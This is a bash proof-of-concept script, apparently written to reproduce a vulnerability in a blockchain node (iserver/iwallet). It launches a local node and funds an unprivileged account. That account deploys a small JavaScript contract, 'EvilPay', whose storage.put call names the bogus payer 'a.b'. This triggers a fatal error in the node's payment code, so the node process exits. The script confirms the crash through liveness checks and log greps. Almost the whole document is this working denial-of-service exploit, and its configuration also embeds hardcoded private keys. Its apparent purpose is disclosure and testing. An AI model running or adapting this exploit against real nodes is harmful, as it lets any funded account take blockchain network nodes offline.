#!/usr/bin/env bash
# paypanic: any account deploys a trivial JS contract whose action calls
# storage.put(k, v, "<contract-like payer>"). RAM cost DataList carries that
# payer. Teller.DoPay treats any id containing "." or starting with "Contract"
# as a contract, looks it up in system.iost/contract_owner, gets nil and hits
# ilog.Fatalf("DoPay failed: contract %v has no owner") -> process exit.
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iwp --expiration 90)
rm -rf /tmp/iwp; mkdir -p /tmp/iwp
sep() { echo; echo "===== $* ====="; }
RPC() { curl -s -m 10 -X POST "127.0.0.1:30001/$1" -d '{}'; }
alive() { kill -0 "$(cat /tmp/nodeP.pid)" 2>/dev/null && echo alive || echo dead; }

cat > /tmp/paypanic.yml <<YML
acc:
  id: producer000
  seckey: "1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
db:
  ldbpath: storageP
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pP
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsP
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageP p2pP logsP; mkdir -p storageP p2pP logsP
(./bin/iserver -f /tmp/paypanic.yml > nodeP.log 2>&1 & echo $! > /tmp/nodeP.pid)
for _ in $(seq 1 60); do RPC getChainInfo | grep -q head_block && break; sleep 2; done
sleep 6
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" sys gas-pledge 100 --account admin 2>&1 | tail -1
"${IW[@]}" sys ram-buy 100000 --account admin 2>&1 | tail -1
timeout 120 "${IW[@]}" account create plain000 --account admin --initial_balance 100 --initial_gas_pledge 60 --initial_ram 20000 2>&1 | tail -1
sleep 2

cat > /tmp/evilpay.js <<'JS'
class EvilPay {
    init() {}
    can_update(d) { return true }
    putbad() {
        storage.put("badkey", "hello", "a.b");
        return "ok"
    }
    putsafe() {
        storage.put("okkey", "hello");
        return "ok"
    }
}
module.exports = EvilPay;
JS
cat > /tmp/evilpay.abi <<'ABI'
{
  "lang": "javascript",
  "version": "1.0.0",
  "abi": [
    {"name": "putbad", "args": [], "payment": 0, "cost_limit": [1, 1, 1], "price_limit": 1},
    {"name": "putsafe", "args": [], "payment": 0, "cost_limit": [1, 1, 1], "price_limit": 1}
  ]
}
ABI

sep "1) deploy EvilPay as plain000 (no role, funded account)"
OUT=$(timeout 120 "${IW[@]}" publish /tmp/evilpay.js /tmp/evilpay.abi --account plain000 2>&1)
echo "$OUT" | tail -4
CID=$(echo "$OUT" | grep -oE 'Contract[1-9A-HJ-NP-Za-km-z]+' | head -1)
echo "CID=[$CID] node=$(alive)"

sep "2) control call putsafe (no custom payer)"
timeout 120 "${IW[@]}" call "$CID" putsafe '[]' --account plain000 2>&1 | tail -2
sleep 2
echo "node=$(alive)"

sep "3) call putbad (payer = a.b)"
timeout 120 "${IW[@]}" call "$CID" putbad '[]' --account plain000 2>&1 | tail -3
sleep 3
echo "node=$(alive)"
echo "--- rpc liveness: $(RPC getChainInfo | head -c 80)"
sep "4) fatal line"
grep -a "DoPay failed" nodeP.log | head -3
grep -a "has no owner" nodeP.log | head -3
echo "--- tail log"
tail -6 nodeP.log
sleep 1
echo "node=$(alive)"
kill $(cat /tmp/nodeP.pid) 2>/dev/null || true
echo "===== PAYPANIC DONE ====="
